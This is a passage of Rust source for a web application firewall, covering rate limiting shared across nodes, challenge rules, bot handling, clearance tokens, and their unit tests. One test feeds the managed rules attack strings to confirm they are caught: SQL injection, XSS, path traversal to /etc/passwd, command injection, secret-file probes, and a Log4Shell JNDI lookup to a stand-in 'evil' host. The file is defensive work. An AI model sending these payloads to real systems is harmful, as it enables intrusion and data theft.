        }
    }

    /// The hottest rate limit counts of this node, for its next report (see super::fleetrate).
    pub fn rate_report(&self) -> Vec<super::fleetrate::RateCount> {
        self.fleet.report(super::stats::now_secs())
    }

    /// The rate limit counts another node reported: weighed in here from now on.
    pub fn absorb_rate(&self, me: &str, node: &str, counts: &[super::fleetrate::RateCount]) {
        self.fleet.absorb(me, node, counts, super::stats::now_secs());
    }

    /// Count one request against a limit of 3 a minute with a two-minute
    /// timeout; whether it is over (for the tests of the reports).
    #[cfg(test)]
    pub fn count_for_test(&self, rule: &str, key: &str) -> bool {
        self.count(rule, key, 3, 60, 120).is_some()
    }

    /// Whether the client is held back here (for the tests of the reports).
    #[cfg(test)]
    pub fn limited_for_test(&self, rule: &str, key: &str) -> bool {
        self.limited(rule, key).is_some()
    }

    /// What the other nodes counted for (rule, key), for the tests of the reports.
    #[cfg(test)]
    pub fn remote_rate(&self, rule: &str, key: &str) -> u64 {
        self.fleet.remote(rule, key, super::stats::now_secs())
    }

    /// A sign-in begun at the built-in site from `ip` (crate::edge::signin::begins): how
    /// long it has to wait when that address began too many.
    pub fn sign_in_begun(&self, ip: IpAddr) -> Option<u64> {
        let key = super::ddos::Key::source(ip).to_string();
        self.count(super::signin::BEGUN, &key, super::signin::BEGUN_A_MINUTE, 60, 0)
    }

    /// Count one request; `Some(retry_after_secs)` when over the limit, by
    /// this node's count and a share of the other nodes' (see super::fleetrate).
    fn count(&self, rule_id: &str, key: &str, threshold: u32, period: u32, timeout: u32) -> Option<u64> {
        let (now, unix) = (Instant::now(), super::stats::now_secs());
        // read before the counters are locked: the view is never locked while they are
        let remote = self.fleet.remote(rule_id, key, unix);
        let period_secs = u64::from(period);
        let period = Duration::from_secs(period_secs);
        let mut counters = self.counters.lock().unwrap();
        if counters.len() > MAX_COUNTERS {
            prune_counters(&mut counters, now);
        }
        let c = counters
            .entry((rule_id.to_string(), key.to_string()))
            .or_insert(Counter { window_start: now, started: unix, count: 0, blocked_until: None, period });
        c.period = period;
        if let Some(until) = c.blocked_until {
            if until > now {
                return Some((until - now).as_secs().max(1));
            }
            *c = Counter { window_start: now, started: unix, count: 0, blocked_until: None, period };
        }
        if now - c.window_start >= period {
            c.window_start = now;
            c.started = unix;
            c.count = 0;
        }
        c.count += 1;
        if self.reporting.load(Ordering::Relaxed) && super::fleetrate::worth_reporting(c.count, threshold) {
            self.fleet.note(rule_id, key, c.count, c.started.saturating_add(period_secs), unix);
        }
        if !super::fleetrate::over(c.count, remote, threshold) {
            return None;
        }
        let window_end = c.window_start + period;
        let until = if timeout > 0 { now + Duration::from_secs(timeout as u64) } else { window_end };
        c.blocked_until = Some(until);
        let secs = (until - now).as_secs();
        if secs >= SHARED_BLOCK_SECS && self.reporting.load(Ordering::Relaxed) {
            let mut out = self.blocks_out.lock().unwrap();
            if out.len() < MAX_OUTBOX {
                out.push(Block { rule: rule_id.to_string(), key: key.to_string(), until: super::stats::now_secs() + secs });
            }
        }
        Some(secs.max(1))
    }

    /// Run all security phases for one request, without the vulnerability
    /// patches (see [`Waf::check_patched`]).
    pub fn check(&self, zone: &ZoneSnap, info: &ReqInfo, body: Option<&[u8]>, ray: &str) -> Verdict {
        self.check_patched(zone, info, body, ray, None)
    }

    /// Run all security phases for one request; `patches` are the
    /// vulnerability patches of the account (crate::vulnpatch), applied in
    /// the managed-rules step unless the zone opts out.
    pub fn check_patched(&self, zone: &ZoneSnap, info: &ReqInfo, body: Option<&[u8]>, ray: &str, patches: Option<&crate::vulnpatch::matcher::Compiled>) -> Verdict {
        self.settle(self.look(zone, info, body, ray, patches))
    }

    /// The same, with nothing written down yet: a request that is stopped
    /// for want of a pass may turn out to carry one (see super::passes), and
    /// is then looked at once more. [`Waf::settle`] is for the last look.
    /// (Only what is let past the challenges counts for a rate limit.)
    pub fn look(&self, zone: &ZoneSnap, info: &ReqInfo, body: Option<&[u8]>, ray: &str, patches: Option<&crate::vulnpatch::matcher::Compiled>) -> Checked {
        let events = std::cell::RefCell::new(Vec::new());
        let verdict = self.run(zone, info, body, ray, patches, Some(&events));
        Checked { verdict, events: events.into_inner() }
    }

    /// The zone's own rules that challenge, and nothing else of the rules: for a sign-in with a
    /// password at the panel, which a rule can ask for the human check (see `Edge::panel_sign_in`).
    pub fn look_challenges(&self, zone: &ZoneSnap, info: &ReqInfo, ray: &str) -> Checked {
        let mut asked = false;
        for (rule, expr) in &zone.firewall {
            let managed = rule.action == "managed_challenge";
            if !(managed || rule.action == "js_challenge") || !rule.managed_by.is_empty() || !expr.matches(info) {
                continue;
            }
            // (the sign-in's own check asks for more: one, not two)
            if info.sign_in && !managed {
                continue;
            }
            let passed = if rule.challenge_every_time { info.passes.contains(&rule.meta.id) } else { self.has_clearance(&zone.zone.id, info, managed) };
            if !passed {
                let event = Self::event(zone, info, ray, "firewall", (rule.meta.id.as_str(), rule.description.as_str()), &rule.action);
                return Checked { verdict: Verdict::Challenge { click: managed, once: rule.challenge_every_time.then(|| rule.meta.id.clone()) }, events: vec![event] };
            }
            asked |= managed;
        }
        // (none of them asked: the check that is there without a rule, crate::edge::signin)
        if super::signin::waits(info, asked) {
            return Checked { verdict: Verdict::Challenge { click: true, once: Some(super::signin::RULE.to_string()) }, events: vec![super::signin::event(zone, info, ray)] };
        }
        Checked { verdict: Verdict::Pass, events: Vec::new() }
    }

    pub fn settle(&self, checked: Checked) -> Verdict {
        for event in checked.events {
            self.attackers.note(&event, unix_now());
            self.record(event);
        }
        checked.verdict
    }

    /// Would the request be stopped before it reached anything, by a rule,
    /// the security level or bot fight mode? Nothing is logged, counted or
    /// spent: what the fcf script asks before it opens a WebSocket or after
    /// one was refused (see crate::edge::challenge::check). Rate limits, the
    /// vulnerability patches and the managed rules are not asked (they look
    /// at what the request carries, not who sends it).
    pub fn would_stop(&self, zone: &ZoneSnap, info: &ReqInfo) -> Verdict {
        self.run(zone, info, None, "", None, None)
    }

    fn run(&self, zone: &ZoneSnap, info: &ReqInfo, body: Option<&[u8]>, ray: &str, patches: Option<&crate::vulnpatch::matcher::Compiled>, events: Option<&std::cell::RefCell<Vec<Event>>>) -> Verdict {
        let dry = events.is_none();
        let log = |source: &'static str, ident: (&str, &str), action: &str| {
            if let Some(events) = events {
                events.borrow_mut().push(Self::event(zone, info, ray, source, ident, action));
            }
        };
        // a program that says what it is (crate::edge::botfight) could never pass a check
        // made for browsers: where its address comes from is no reason to ask for one
        let program = super::botfight::says_what_it_is(info);
        // 1. custom firewall rules
        let mut asked = false;
        for (rule, expr) in &zone.firewall {
            if !expr.matches(info) || (program && rule.managed_by == super::autofw::MANAGED_BY_NETWORKS) {
                continue;
            }
            let ident = (rule.meta.id.as_str(), rule.description.as_str());
            match rule.action.as_str() {
                "skip" => {
                    log("firewall", ident, "skip");
                    return Verdict::Skipped;
                }
                "log" => log("firewall", ident, "log"),
                // (a sign-in's own check asks for more, below: one, not two)
                "js_challenge" if info.sign_in => {}
                "js_challenge" | "managed_challenge" => {
                    let managed = rule.action == "managed_challenge";
                    let passed = if rule.challenge_every_time {
                        // its pass is looked up, and used up, by crate::edge::passes; asked
                        // ahead, a rule that challenges every time always will
                        info.passes.contains(&rule.meta.id)
                    } else {
                        self.has_clearance(&zone.zone.id, info, managed)
                    };
                    if !passed {
                        log("firewall", ident, &rule.action);
                        if info.ip.is_none() {
                            return Verdict::Block { rule_id: rule.meta.id.clone() };
                        }
                        return Verdict::Challenge { click: managed, once: rule.challenge_every_time.then(|| rule.meta.id.clone()) };
                    }
                    asked |= managed;
                }
                _ => {
                    log("firewall", ident, "block");
                    return Verdict::Block { rule_id: rule.meta.id.clone() };
                }
            }
        }

        // 1a. a sign-in to fucf itself (crate::edge::signin): the human check, unless a rule above
        // asked for it (or let the request through)
        if super::signin::waits(info, asked) && info.ip.is_some() {
            if let Some(events) = events {
                events.borrow_mut().push(super::signin::event(zone, info, ray));
            }
            return Verdict::Challenge { click: true, once: Some(super::signin::RULE.to_string()) };
        }

        // 1b. API Shield's own actions (crate::edge::apishield), after the
        // custom rules so that one of them can skip or act on the fields first
        if let Some((rule_id, what, action)) = super::apishield::mitigation(&zone.zone.settings, info) {
            log("api_shield", (rule_id, &what), action);
            if action == "block" {
                return Verdict::Block { rule_id: rule_id.to_string() };
            }
        }

        // 1c. AI crawlers (crate::edge::aibots), when the zone blocks them; a
        // `skip` rule above lets one in
        if let Some(crawler) = super::aibots::mitigation(&zone.zone.settings, info) {
            let what = format!("AI crawler {} ({}, {})", crawler.token, crawler.operator, crawler.purpose.name());
            log("ai_bots", (crawler.token, &what), "block");
            return Verdict::Block { rule_id: "ai_bots".to_string() };
        }

        // 2. the security level: by the threat score of the visitor's address, except for
        // programs that say what they are (under attack: everybody, programs too), a
        // challenge unless already passed
        let level = super::challenge::Level::of(&zone.zone.settings.security_level);
        let exempt = info.path.starts_with("/.well-known/acme-challenge/") || info.path.starts_with("/cdn-cgi/");
        let spared = exempt || (program && level != super::challenge::Level::UnderAttack);
        if let Some(click) = level.challenge(info.threat).filter(|_| !spared) {
            if !self.has_clearance(&zone.zone.id, info, click) {
                let setting = zone.zone.settings.security_level.as_str();
                let what = if setting == "under_attack" { "Under attack mode".to_string() } else { format!("Security level {setting}: threat score {}{}", info.threat, Self::listed(info)) };
                log("security_level", (setting, &what), if click { "managed_challenge" } else { "js_challenge" });
                return match info.ip {
                    Some(_) => Verdict::Challenge { click, once: None },
                    None => Verdict::Block { rule_id: setting.to_string() },
                };
            }
        }

        // 2b. bot fight mode (crate::edge::botfight): what looks automated
        // gets a JS challenge where one can be shown (a page load, a call
        // from a page), unless it already passed one; a WebSocket or a
        // client that is no browser is let on or refused, never challenged;
        // a program that says what it is, is stopped at high alone
        let mode = zone.zone.settings.bot_fight_mode.as_str();
        let tcp_ja4 = Some(info.ja4.as_str()).filter(|j| j.starts_with('t'));
        if let (Some((why, act)), Some(_)) = (super::botfight::decide(mode, info, tcp_ja4), info.ip) {
            if !self.has_clearance(&zone.zone.id, info, false) {
                let what = format!("Bot fight mode {mode}: {}", super::botfight::explain(why, info));
                match act {
                    super::botfight::Act::Challenge => {
                        log("bot_fight", (why, &what), "js_challenge");
                        return Verdict::Challenge { click: false, once: None };
                    }
                    // asked by a page (the fcf script, before a WebSocket opens): the page
                    // can show the check, and a pass lets the socket through as it does here
                    super::botfight::Act::Block if dry => return Verdict::Challenge { click: false, once: None },
                    super::botfight::Act::Block => {
                        log("bot_fight", (why, &what), "block");
                        return Verdict::Block { rule_id: "bot_fight".to_string() };
                    }
                }
            }
        }

        if dry {
            return Verdict::Pass;
        }
        // 3. rate limits
        if let Some(ip) = info.ip {
            for (rule, expr) in &zone.rate_limits {
                if !expr.matches(info) {
                    continue;
                }
                let key = rule.key(info, ip);
                // a rule that counts answers by their status counts once the answer is there (see `answered`)
                let over = match rule.status_codes.is_empty() {
                    true => self.count(&rule.meta.id, &key, rule.threshold, rule.period, rule.mitigation_timeout),
                    false => self.limited(&rule.meta.id, &key),
                };
                if let Some(retry_after) = over {
                    let ident = (rule.meta.id.as_str(), rule.description.as_str());
                    log("ratelimit", ident, &rule.action);
                    if rule.action == "block" {
                        return Verdict::RateLimited { retry_after };
                    }
                }
            }
        }

        // 4a. the vulnerability patches: signatures of published exploits,
        // each with its own action (crate::vulnpatch), unless the zone opts out
        if let Some(patches) = patches.filter(|_| zone.zone.settings.vuln_patches != "off") {
            for hit in patches.check(info, body, unix_now()) {
                log("vuln_patch", (hit.cve.as_str(), hit.description.as_str()), hit.action);
                if hit.action == "block" {
                    return Verdict::Block { rule_id: hit.cve };
                }
            }
        }

        // 4b. managed ruleset
        let mode = zone.zone.settings.waf.as_str();
        if mode != "off" {
            let recent = info.ip.map(super::wafscore::recent).unwrap_or(0);
            if let Some(hit) = super::wafscore::check_with(info, body, &zone.zone.settings, recent) {
                let mut event = Self::event(zone, info, ray, "managed", (&hit.rule, &hit.description), mode);
                event.weak = !hit.confident;
                // what this address tried weighs on its next requests (see
                // super::wafscore); a zone only logging lends no weight, as
                // its hits do not count for the automatic firewall either
                if let (Some(ip), true) = (info.ip, hit.confident && mode == "block") {
                    super::wafscore::remember(ip, hit.score);
                }
                if let Some(events) = events {
                    events.borrow_mut().push(event);
                }
                if mode == "block" {
                    return Verdict::Block { rule_id: hit.rule };
                }
            }
        }
        Verdict::Pass
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn info(uri: &str) -> ReqInfo {
        let (path, query) = uri.split_once('?').unwrap_or((uri, ""));
        ReqInfo {
            ip: Some("198.51.100.7".parse().unwrap()),
            method: "GET".into(),
            host: "example.com".into(),
            path: path.into(),
            query: query.into(),
            headers: vec![("user-agent".into(), "Mozilla/5.0".into())],
            ..Default::default()
        }
    }

    #[test]
    fn managed_rules_catch_attacks() {
        let hit = |uri: &str| managed_match(&info(uri), None).map(|m| m.0);
        assert_eq!(hit("/item?id=1%20UNION%20SELECT%20password%20FROM%20users").as_deref(), Some("100001"));
        assert_eq!(hit("/item?id=1'+or+'1'='1").as_deref(), Some("100001"));
        assert_eq!(hit("/login?user=admin'--").as_deref(), Some("100001"));
        assert_eq!(hit("/s?q=%3Cscript%3Ealert(1)%3C/script%3E").as_deref(), Some("100002"));
        assert_eq!(hit("/s?q=%253Cscript%253E").as_deref(), Some("100002")); // double encoded
        assert_eq!(hit("/s?q=<img src=x onerror=alert(1)>").as_deref(), Some("100002"));
        assert_eq!(hit("/download?file=../../../../etc/passwd").as_deref(), Some("100003"));
        assert_eq!(hit("/download?file=..%2f..%2fsecret").as_deref(), Some("100003"));
        assert_eq!(hit("/ping?host=8.8.8.8;cat+/etc/hostname").as_deref(), Some("100004"));
        assert_eq!(hit("/.env").as_deref(), Some("100005"));
        assert_eq!(hit("/.git/config").as_deref(), Some("100005"));
        assert_eq!(hit("/backup.sql").as_deref(), Some("100005"));
        assert_eq!(hit("/?x=${jndi:ldap://evil/a}").as_deref(), Some("100007"));

        let mut scanner = info("/");
        scanner.headers = vec![("user-agent".into(), "sqlmap/1.7".into())];
        assert_eq!(managed_match(&scanner, None).map(|m| m.0).as_deref(), Some("100006"));
        let mut hdr = info("/");
        hdr.headers.push(("x-api-version".into(), "${jndi:ldap://evil/a}".into()));
        assert_eq!(managed_match(&hdr, None).map(|m| m.0).as_deref(), Some("100007"));
        let body = b"comment=%3Cscript%3Ealert(1)%3C%2Fscript%3E";
        let mut form = info("/post");
        form.headers.push(("content-type".into(), "application/x-www-form-urlencoded".into()));
        assert_eq!(managed_match(&form, Some(body)).map(|m| m.0).as_deref(), Some("100002"));
        assert_eq!(managed_match(&info("/post"), Some(body)).map(|m| m.0).as_deref(), Some("100002"), "a form without its content type");
    }

    #[test]
    fn managed_rules_allow_normal_traffic() {
        for uri in [
            "/",
            "/products?category=shoes&sort=price&id=42",
            "/search?q=select+a+union+card+from+the+list",
            "/blog/2024/how-to-drop-a-table-in-sql",
            "/article?title=Tom+%26+Jerry&id=7&order=asc",
            "/api/v1/users/123/orders?limit=10&offset=20",
            "/static/js/app.min.js?v=1.2.3",
            "/docs/environment.html",
            "/path/with.dots/file.name.txt",
            "/q?expr=1%2B1%3D2&note=it's+fine",
            "/callback?redirect=https://example.com/home",
        ] {
            assert_eq!(managed_match(&info(uri), None), None, "{uri}");
        }
        let json = br#"{"name":"O'Brien","bio":"I select the best options from a list; or so I think."}"#;
        assert_eq!(managed_match(&info("/api"), Some(json)), None);
    }

    #[test]
    fn a_client_over_a_limit_on_one_node_is_over_it_on_the_others() {
        let (here, there) = (Waf::new(), Waf::new());
        here.set_reporting();
        (0..4).for_each(|_| {
            here.count("r", "k", 3, 60, 120);
        });
        assert!(here.rate_news());
        let blocks = here.take_blocks();
        assert_eq!((blocks.len(), blocks[0].rule.as_str(), blocks[0].key.as_str()), (1, "r", "k"));
        assert!(here.take_blocks().is_empty() && there.limited("r", "k").is_none());
        there.absorb_blocks(&blocks);
        assert!(there.limited("r", "k").is_some() && there.limited("r", "other").is_none());
        // one that is over already says nothing
        there.absorb_blocks(&[Block { rule: "r".into(), key: "late".into(), until: 1 }]);
        assert!(there.limited("r", "late").is_none());
    }

    #[test]
    fn a_client_spread_over_the_nodes_is_held_back_by_their_counts_together() {
        let (here, there, quiet) = (Waf::new(), Waf::new(), Waf::new());
        here.set_reporting();
        // limit 10: 5 is not past half and is not told, 6 is
        (0..5).for_each(|_| assert_eq!(here.count("r", "k", 10, 60, 0), None));
        assert!(here.rate_report().is_empty() && !here.rate_news());
        assert_eq!(here.count("r", "k", 10, 60, 0), None);
        assert!(here.rate_news());
        let told = here.rate_report();
        assert_eq!((told.len(), told[0].rule.as_str(), told[0].key.as_str(), told[0].count), (1, "r", "k", 6));
        let left = told[0].until.saturating_sub(super::super::stats::now_secs());
        assert!((59..=60).contains(&left), "the window it was counted in ends in a minute: {left}");
        // a node that does not report keeps no hot counts
        (0..8).for_each(|_| {
            quiet.count("r", "k", 10, 60, 0);
        });
        assert!(quiet.rate_report().is_empty());
        // there, 6 elsewhere weigh 3: the 8th request is the 11th
        there.absorb_rate("there", "here", &told);
        (0..7).for_each(|_| assert_eq!(there.count("r", "k", 10, 60, 0), None));
        assert!(there.count("r", "k", 10, 60, 0).is_some());
        // the same report again adds nothing; other keys and rules are not touched
        there.absorb_rate("there", "here", &told);
        assert_eq!(there.count("r", "other", 10, 60, 0), None);
        assert_eq!(there.count("r2", "k", 10, 60, 0), None);
        // its own counts, back from a peer, are not counted twice
        here.absorb_rate("here", "here", &told);
        (0..4).for_each(|_| assert_eq!(here.count("r", "k", 10, 60, 0), None));
        assert!(here.count("r", "k", 10, 60, 0).is_some(), "the 11th of its own");
    }

    #[test]
    fn clients_are_told_apart_by_what_the_rule_names() {
        let rule: crate::items::RateLimit =
            serde_json::from_value(serde_json::json!({ "threshold": 1, "period": 1, "characteristics": ["ip", "header:x-api-key", "cookie:Sid"], "status_codes": ["401", 403] })).unwrap();
        let info = ReqInfo { headers: vec![("x-api-key".into(), "abc".into()), ("cookie".into(), "a=1; Sid=xyz".into())], ..Default::default() };
        assert_eq!(rule.key(&info, "198.51.100.7".parse().unwrap()), "198.51.100.7\u{1f}abc\u{1f}xyz");
        assert_eq!(rule.status_codes, [401, 403]);
        let plain: crate::items::RateLimit = serde_json::from_value(serde_json::json!({ "threshold": 1, "period": 1 })).unwrap();
        assert_eq!(plain.key(&info, "198.51.100.7".parse().unwrap()), "198.51.100.7");
        let v6 = |ip: &str| plain.key(&info, ip.parse().unwrap());
        assert!(v6("2001:470:1:2::1") == v6("2001:470:1:2:ffff::9") && v6("2001:470:1:2::1") != v6("2001:470:1:3::1"), "an IPv6 visitor is its /64");
    }

    #[test]
    fn rate_limit_window() {
        let waf = Waf::new();
        let ip: IpAddr = "198.51.100.7".parse().unwrap();
        for _ in 0..3 {
            assert_eq!(waf.count("r", &ip.to_string(), 3, 60, 0), None);
        }
        assert!(waf.count("r", &ip.to_string(), 3, 60, 0).is_some());
        assert!(waf.count("r", &ip.to_string(), 3, 60, 0).is_some());
        // other clients and other rules are unaffected
        assert_eq!(waf.count("r", "198.51.100.8", 3, 60, 0), None);
        assert_eq!(waf.count("r2", &ip.to_string(), 3, 60, 0), None);
    }

    #[test]
    fn a_flood_of_keys_on_one_rule_does_not_reset_another_rules_counts() {
        let waf = Waf::new();
        let victim = "198.51.100.7";
        assert_eq!(waf.count("zone-b-login", victim, 3, 600, 600), None);
        assert_eq!(waf.count("zone-b-login", victim, 3, 600, 600), None);
        assert_eq!(waf.count("zone-b-login", victim, 3, 600, 600), None);
        // one more is over: blocked; a second client is near its limit
        assert!(waf.count("zone-b-login", victim, 3, 600, 600).is_some());
        assert_eq!(waf.count("zone-b-login", "198.51.100.8", 3, 600, 600), None);
        assert_eq!(waf.count("zone-b-login", "198.51.100.8", 3, 600, 600), None);
        // a flood of fresh keys against another zone's rule, all in their window
        for i in 0..(MAX_COUNTERS as u32 + 10) {
            waf.count("zone-a-flood", &format!("k{i}"), 1000, 600, 0);
        }
        assert!(waf.count("zone-b-login", victim, 3, 600, 600).is_some(), "still blocked");
        assert_eq!(waf.count("zone-b-login", "198.51.100.8", 3, 600, 600), None);
        assert!(waf.count("zone-b-login", "198.51.100.8", 3, 600, 600).is_some(), "its count was kept");
        assert!(waf.counters.lock().unwrap().len() <= MAX_COUNTERS + 1, "memory stays bounded");
    }

    #[test]
    fn pruning_makes_room_for_many_keys_at_once() {
        let now = Instant::now();
        let live = || Counter { window_start: now, started: 0, count: 1, blocked_until: None, period: Duration::from_secs(600) };
        let mut counters = HashMap::new();
        // many rules, none of them a flood on its own, all in their window
        for i in 0..MAX_COUNTERS + 1 {
            counters.insert((format!("rule-{}", i % 50), format!("k{i}")), live());
        }
        counters.insert(("small".to_string(), "k".to_string()), live());
        prune_counters(&mut counters, now);
        assert!(counters.len() <= PRUNE_TO, "{}", counters.len());
        assert!(counters.len() > PRUNE_TO / 2, "only as many rules as it takes: {}", counters.len());
        assert!(counters.contains_key(&("small".to_string(), "k".to_string())), "the smallest rule keeps its counts");
    }

    #[test]
    fn clearance_tokens() {
        let waf = Waf::new();
        let mut req = info("/");
        let token = waf.clearance_token("zone-a", req.ip.unwrap());
        assert!(!waf.has_clearance("zone-a", &req, false));
        req.headers.push(("cookie".into(), format!("a=b; {CLEARANCE_COOKIE}={token}")));
        assert!(waf.has_clearance("zone-a", &req, false));
        // bound to the zone, the client IP, and tamper-proof
        assert!(!waf.has_clearance("zone-b", &req, false));
        req.ip = Some("198.51.100.99".parse().unwrap());
        assert!(!waf.has_clearance("zone-a", &req, false));
        let mut forged = info("/");
        forged.headers.push(("cookie".into(), format!("{CLEARANCE_COOKIE}=99999999999.{}", "ab".repeat(32))));
        assert!(!waf.has_clearance("zone-a", &forged, false));

        // bound to the browser: another User-Agent from the same address is challenged
        let mut req = info("/");
        req.headers.retain(|(k, _)| k != "user-agent");
        req.headers.push(("user-agent".into(), "Mozilla/5.0 Firefox/133.0".into()));
        let token = waf.clearance_for("zone-a", req.ip.unwrap(), "Mozilla/5.0 Firefox/133.0", true);
        req.headers.push(("cookie".into(), format!("{CLEARANCE_COOKIE}={token}")));
        assert!(waf.has_clearance("zone-a", &req, false) && waf.has_clearance("zone-a", &req, true));
        let mut other = req.clone();
        other.headers.retain(|(k, _)| k != "user-agent");
        other.headers.push(("user-agent".into(), "python-requests/2.32".into()));
        assert!(!waf.has_clearance("zone-a", &other, false));

        // graded: a JS challenge's pass is not a managed challenge's; a managed one is good for both
        req.headers.retain(|(k, _)| k != "cookie");
        let js = waf.clearance_for("zone-a", req.ip.unwrap(), "Mozilla/5.0 Firefox/133.0", false);
        req.headers.push(("cookie".into(), format!("{CLEARANCE_COOKIE}={js}")));
        assert!(waf.has_clearance("zone-a", &req, false) && !waf.has_clearance("zone-a", &req, true));
        // a node from before the grades made clearances of the address alone: taken for both while they last
        let mut old = info("/");
        old.headers.push(("cookie".into(), format!("{CLEARANCE_COOKIE}={}", waf.clearance_token("zone-a", old.ip.unwrap()))));
        assert!(waf.has_clearance("zone-a", &old, true));

        // nodes started with the same secret accept each other's clearances
        let (a, b, c) = (Waf::with_secret(b"fleet"), Waf::with_secret(b"fleet"), Waf::with_secret(b"other"));
        let mut req = info("/");
        req.headers.push(("cookie".into(), format!("{CLEARANCE_COOKIE}={}", a.clearance_token("z", req.ip.unwrap()))));
        assert!(a.has_clearance("z", &req, false) && b.has_clearance("z", &req, false) && !c.has_clearance("z", &req, false));
        // an upgraded full node makes clearances with the new secret and still takes the old ones;
        // an accelerate node with a credential knows only the new one
        let full = Waf::with_secret(b"edge").also_taking(Some(b"fleet"));
        let accel = Waf::with_secret(b"edge");
        assert!(full.has_clearance("z", &req, false) && !accel.has_clearance("z", &req, false), "made with the token before the upgrade");
        let mut req = info("/");
        req.headers.push(("cookie".into(), format!("{CLEARANCE_COOKIE}={}", full.clearance_token("z", req.ip.unwrap()))));
        assert!(accel.has_clearance("z", &req, false) && !a.has_clearance("z", &req, false));
        assert!(accel.mac_ok("x", &full.mac("x")) && full.mac_ok("x", &a.mac("x")) && !accel.mac_ok("x", &a.mac("x")));
    }

    #[test]
    fn events_travel_to_the_primary_and_survive_restarts() {
        let store = crate::store::testutil::temp_store();
        let zone = store.create_zone("example.com").unwrap().id;
        let snap = store.snapshot();
        let zs = snap.find_zone("example.com").unwrap();
        let (primary, replica) = (Waf::new(), Waf::new());
        replica.set_reporting();

        replica.log(zs, &info("/.env"), "ray1", "managed", ("100005", "Sensitive file probe"), "block");
        std::thread::sleep(Duration::from_millis(2));
        primary.log(zs, &info("/admin"), "ray2", "firewall", ("r1", "no admin"), "block");
        assert!(primary.take_outbox().is_empty(), "only replicas keep an outbox");
        let batch = replica.take_outbox();
        assert!(batch.len() == 1 && replica.take_outbox().is_empty());
        // what travels is plain JSON
        let batch: Vec<Event> = serde_json::from_str(&serde_json::to_string(&batch).unwrap()).unwrap();
        primary.absorb("eu", batch);

        let seen = primary.events(&zone, 10);
        assert_eq!(seen.iter().map(|e| (e.ray_id.as_str(), e.node.as_str())).collect::<Vec<_>>(), [("ray2", ""), ("ray1", "eu")]);
        assert_eq!(replica.events(&zone, 10).len(), 1, "the replica keeps its own view");

        let path = std::env::temp_dir().join(format!("fucf-events-{}.json", uuid::Uuid::new_v4().simple()));
        primary.save(&path).unwrap();
        let restarted = Waf::new();
        restarted.load(&path);
        assert_eq!(restarted.events(&zone, 10).len(), 2);
        std::fs::remove_file(&path).unwrap();
        primary.save(&path).unwrap();
        assert!(!path.exists(), "nothing changed, nothing written");
    }
}
